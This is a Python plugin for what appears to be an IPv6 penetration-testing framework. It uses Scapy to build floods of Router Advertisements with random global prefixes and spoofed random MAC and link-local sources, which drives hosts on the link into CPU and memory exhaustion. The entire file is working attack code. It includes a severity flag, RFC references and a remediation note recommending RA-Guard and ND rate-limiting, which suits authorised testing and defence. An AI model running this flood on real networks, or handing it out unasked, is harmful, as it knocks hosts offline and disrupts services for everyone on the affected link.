"""Router Advertisement flood (survey 2.2.1, flood variant).

Root cause: a host autoconfigures an address for every advertised prefix and runs DAD
for each. Flooding the link with RAs carrying many distinct random prefixes (and random
sources, so simple per-source filtering does not help) drives host CPU and memory up
until stacks freeze (Najjar et al., Computers 2023).

Build ``num`` distinct RAs; send the batch ``count`` times (``--count 0`` = continuous).
Use ``--rate`` to cap packets per second.
"""
from __future__ import annotations

import random

from scapy.layers.inet6 import (
    ICMPv6ND_RA,
    ICMPv6NDOptPrefixInfo,
    ICMPv6NDOptSrcLLAddr,
    IPv6,
)

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption


def _rand_mac() -> str:
    return "02:" + ":".join(f"{random.randint(0, 255):02x}" for _ in range(5))


def _rand_link_local() -> str:
    tail = ":".join(f"{random.randint(0, 0xffff):x}" for _ in range(4))
    return "fe80::" + tail


def _rand_global_prefix() -> str:
    groups = [random.randint(0, 0xffff) for _ in range(4)]
    groups[0] = (groups[0] & 0x3fff) | 0x2000  # keep inside global unicast 2000::/3
    return ":".join(f"{g:x}" for g in groups) + "::"


class RAFlood(AttackPlugin):
    id = "nd-ra-flood"
    name = "Router Advertisement flood"
    category = "nd"
    aliases = ("ra-flood", "flood-ra")
    description = (
        "Flood the link with RAs carrying many random prefixes and random sources, "
        "forcing each host to autoconfigure + run DAD per prefix (CPU/memory DoS)."
    )
    survey_ref = "2.2.1"
    rfc_refs = ("RFC 4861 Sec 4.2", "RFC 6105")
    efficacy = (
        "Link-local CPU/memory DoS only where hosts autoconfigure every advertised prefix "
        "without limits; RA-Guard and per-host prefix caps blunt it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("num", "number of distinct RAs to build per batch",
                         default=256, type=int),
            PluginOption("fixed-source", "reuse our real source instead of randomising it",
                         default=False, is_flag=True),
        ]

    def build(self, ctx: AttackContext) -> list:
        num = max(1, int(ctx.opt("num", 256)))
        randomize = not ctx.opt("fixed-source")
        pkts = []
        for _ in range(num):
            src_mac = _rand_mac() if randomize else ctx.src_mac
            src_ip = _rand_link_local() if randomize else ctx.src_ip
            eth = wire.ether_for(wire.ALL_NODES, src_mac)
            ra = ICMPv6ND_RA(routerlifetime=1800, prf=1, chlim=64)
            pkt = (eth / IPv6(src=src_ip, dst=wire.ALL_NODES, hlim=255) / ra
                   / ICMPv6NDOptPrefixInfo(prefixlen=64, prefix=_rand_global_prefix(),
                                           L=1, A=1, validlifetime=1800,
                                           preferredlifetime=1800)
                   / ICMPv6NDOptSrcLLAddr(lladdr=src_mac))
            pkts.append(pkt)
        return pkts

    def remediation(self) -> str:
        return (
            "Deploy RA-Guard (RFC 6105) to permit RAs only from authorised router ports, "
            "and rate-limit ND on the switch so a flood from rogue ports is dropped."
        )
